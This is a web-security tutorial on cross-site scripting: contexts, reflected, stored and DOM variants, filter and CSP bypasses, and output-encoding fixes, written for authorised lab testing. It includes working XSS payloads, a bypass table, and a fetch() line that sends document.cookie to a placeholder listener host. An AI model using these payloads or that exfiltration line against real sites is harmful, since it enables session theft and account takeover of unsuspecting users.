## Know — Foundations and terminology

Cross-site scripting (XSS) lets attacker-controlled JavaScript run in another user's browser in the context of a trusted site. The script can read page data, act as the victim, steal tokens not protected from scripts, or modify what the user sees. XSS is not one bug but a family of context failures: the same input is harmless in one part of a page and dangerous in another.

### Key terms

| Term | What it means in plain English |
| --- | --- |
| **Reflected XSS** | The payload is included in the immediate response, usually through a URL parameter. |
| **Stored XSS** | The payload is saved on the server and served to other users later, such as in a comment or profile. |
| **DOM-based XSS** | Client-side JavaScript takes attacker-controlled data from a source and writes it into a dangerous sink. |
| **Source and sink** | A source is untrusted input such as location.hash; a sink is a dangerous operation such as innerHTML. |
| **Encoding** | Converting characters so the browser treats them as data in a specific context, such as HTML, attribute, URL or JavaScript. |
| **Content Security Policy (CSP)** | A response header that restricts which scripts and sources a page may load. |

### Context decides everything

The same string is harmless in one part of a page and executable in another. XSS
testing is the discipline of locating where your input lands and what that context
does with it.

Cross-site scripting (XSS) is a vulnerability that allows attackers to inject malicious scripts into web pages viewed by other users. When a victim visits the affected page, the malicious script executes in their browser, which can lead to data theft, session hijacking, or other attacks.

### Learning objectives

By the end of this tutorial you will be able to:

- Identify HTML, attribute, URL, JavaScript and CSS contexts.
- Test reflected, stored and DOM-based variants separately.
- Build a proof of concept that demonstrates impact without harming users.
- Apply output encoding and safe DOM APIs as the fix.
- Understand what XSS is and how it works.

### Prerequisites

- **Web basics:** Complete "Web basics for beginners" to understand HTTP, URLs and client-server communication.
- **HTTP fundamentals:** Complete "HTTP fundamentals for testers" or "HTTP request/response analysis".
- A lab with reflected and stored input.
- Burp Suite and browser DevTools.
- Basic JavaScript.

## Understand — How it works under the hood

The browser parses HTML into elements, attributes, JavaScript and URLs, and different contexts have different escape rules. In HTML text, angle brackets start tags. Inside an attribute, a quote can close the value and add an event handler. Inside a script block, the JavaScript parser applies its own rules, so HTML encoding is not enough. In a URL, javascript: can become executable. DOM XSS happens entirely in the browser: JavaScript reads a source and passes it to a sink without safe handling. Stored XSS persists because the database becomes a delivery mechanism to every later visitor.

### How it works, step by step

1. **Find where input appears.** Submit a unique marker and locate it in the HTML source, attributes, scripts and DOM.
2. **Identify the context.** Decide whether you are in HTML text, an attribute, a URL, JavaScript or CSS.
3. **Build a context-appropriate proof.** Start with a harmless marker such as a dialog or console log in a lab.
4. **Test delivery and persistence.** Compare reflected, stored and DOM paths and check who else sees the payload.
5. **Show impact and fix.** Demonstrate one concrete effect, then encode output and use safe DOM APIs.

## Practice — Step-by-step walkthrough

> Work only in an authorised lab or within a written scope. Use test accounts and test data, keep the request rate low, and stop once you have enough evidence to prove the point.

### What is cross-site scripting?

Cross-site scripting (XSS) is a security vulnerability that allows an attacker to inject malicious scripts into web pages that are viewed by other users. The script executes in the victim's browser under the context of the vulnerable website.

**How XSS works:**
1. An application accepts user input without properly validating or encoding it
2. The application includes that input in a web page
3. When a victim views the page, the malicious script executes in their browser
4. The script can access cookies, session data, or perform actions as the victim

**Why XSS matters:**
- **Session theft:** Steal session cookies to impersonate users
- **Data theft:** Access sensitive data from the page
- **Action execution:** Perform actions on behalf of the victim
- **Phishing:** Inject fake login forms to steal credentials
- **Defacement:** Modify the appearance of the website

**Types of XSS:**
- **Reflected XSS:** The malicious script is reflected off the web server, such as in an error message or search result
- **Stored XSS:** The malicious script is stored on the server and served to users who view the affected page
- **DOM-based XSS:** The vulnerability exists in client-side code rather than server-side code

### Contexts and what escapes them

| Context | Example | Escape strategy |
| --- | --- | --- |
| HTML body | `<p>INPUT</p>` | `<b>` becomes markup |
| Attribute | `<input value="INPUT">` | `"` breaks out |
| URL attribute | `<a href="INPUT">` | `javascript:` scheme |
| Script block | `var x = "INPUT";` | `"` and `</script>` |
| CSS | `style="color: INPUT"` | `expression`, `url()` |
| JSON in HTML | `{"q":"INPUT"}` | `</script>` breakout |

Start by sending a unique marker and finding it in the response:

```bash
curl -s 'https://lab.example/search?q=zqx9182' | grep -n 'zqx9182'
```

Look at the surrounding characters. They tell you what you need to close.

### Reflected XSS

```http
GET /search?q=<script>alert(document.domain)</script>
```

If the response contains the script unencoded, the page executes it. Many filters
block `<script>`; try alternatives that work in the same context:

```html
<img src=x onerror=alert(document.domain)>
<svg onload=alert(document.domain)>
"><img src=x onerror=alert(1)>
```

> [!TIP]
> `alert()` proves execution. `document.domain` proves which origin executed it,
> which is what matters for impact.

### Stored XSS

Feed the payload through a persistence point: profile name, comment, filename,
support ticket, or an admin-reviewed field. Then load the page that renders it.

Stored XSS in an admin panel is often rated higher because it reaches privileged
users. Stored XSS in a public page affects every visitor.

Test both the direct view and any secondary rendering: exports, emails, PDFs and
admin dashboards may render the same data with different encoding.

### DOM-based XSS

The payload never reaches the server. Look for sources and sinks:

| Source | Sink |
| --- | --- |
| `location.hash` | `innerHTML` |
| `location.search` | `document.write` |
| `postMessage` | `eval` |
| `localStorage` | `setAttribute("href", ...)` |

Example:

```js
// Vulnerable
const name = new URLSearchParams(location.search).get("name");
document.getElementById("greeting").innerHTML = `Hello ${name}`;
```

`?name=<img src=x onerror=alert(1)>` executes without a server round trip. Burp's
DOM Invader automates source-to-sink tracing in Chromium.

### Proving impact

A report needs more than an alert box. Show one of:

- Session-relevant action performed as the victim (change email, create API key).
- Data exfiltration to a listener you control, using your own account.
- Bypass of a CSRF token by reading it from the DOM.

Use a harmless marker:

```html
<script>
fetch("https://your-listener.example/collect?c=" + document.cookie);
</script>
```

With `HttpOnly` cookies this returns nothing — which is itself useful evidence
about impact. Prefer demonstrating an action over cookie theft.

### Filters and bypasses

| Filter | Approach |
| --- | --- |
| `<script>` blocked | Event handlers on allowed tags |
| `on*` stripped | Alternative tags, SVG, `<details open ontoggle>` |
| Parentheses blocked | Template literals, `alert\`1\`` |
| Encoding applied once | Double encoding may decode twice |
| CSP blocks inline | Look for a JSONP endpoint or an allowed CDN |

A Content Security Policy that blocks inline script changes exploitability. Test
whether the policy is enforced (check the console) rather than assuming.

## Master — Advanced edge cases, chaining and defense

Experienced testers look for DOM XSS in single-page apps where server responses look clean. They inspect source-to-sink flows, framework escape hatches such as dangerouslySetInnerHTML or bypassSecurityTrust, and postMessage handlers that do not check origin. They know CSP can block inline scripts but may be bypassed by allowed CDNs, JSONP endpoints or missing base-uri. They distinguish self-XSS from a real attack. Fixes depend on context: HTML-encode text, quote and encode attributes, use textContent instead of innerHTML, validate URL schemes and set a strict CSP with nonces or hashes.

### Defense and remediation

- Encode output for the exact context and use framework safe APIs instead of raw HTML insertion.
- Use a strict Content Security Policy with nonces and avoid unsafe-inline and unsafe-eval.
- Mark session cookies HttpOnly and validate or sanitise untrusted HTML with a maintained library.

### The fix

Encode on output for the destination context:

- HTML body: HTML-entity encode `<`, `>`, `&`, `"`, `'`.
- Attribute: quote attributes and encode quotes.
- JavaScript: serialise with `JSON.stringify`, never string concatenation.
- URL: validate the scheme against an allow-list.

Prefer safe DOM APIs:

```js
// Vulnerable
el.innerHTML = userInput;

// Fixed: text is never parsed as markup
el.textContent = userInput;
```

In React, `{userInput}` is escaped, but `dangerouslySetInnerHTML` is not. Server
side, a templating engine with auto-escaping is safer than string concatenation.

Defence in depth: `HttpOnly` cookies, a restrictive CSP, and input validation for
shape (never as the only control).

### Common mistakes

- Testing only `<script>alert(1)</script>`.
- Reporting self-XSS (payload only the victim can type) as a vulnerability.
- Ignoring the context and claiming a payload "should work".
- Forgetting stored XSS in admin-only views.
- Missing DOM XSS because the server response is clean.

### Toolbox

| Purpose | Tool |
| --- | --- |
| Manual testing | Burp Repeater |
| DOM tracing | DOM Invader, DevTools |
| Payload reference | PortSwigger XSS cheat sheet |
| Lab practice | PortSwigger Academy XSS labs |

### Practice lab

1. Find a reflected parameter and determine its context from the raw response.
2. Escape an attribute context with a quoted payload.
3. Store a payload in a profile field and load the page that renders it.
4. Trace a DOM sink with DevTools and confirm execution client-side.
5. Fix the DOM example with `textContent` and verify the payload renders as text.

### Further reading

- OWASP — XSS Prevention Cheat Sheet.
- PortSwigger Academy — Cross-site scripting labs.
- OWASP WSTG — Testing for XSS (WSTG-INPV-01/02).
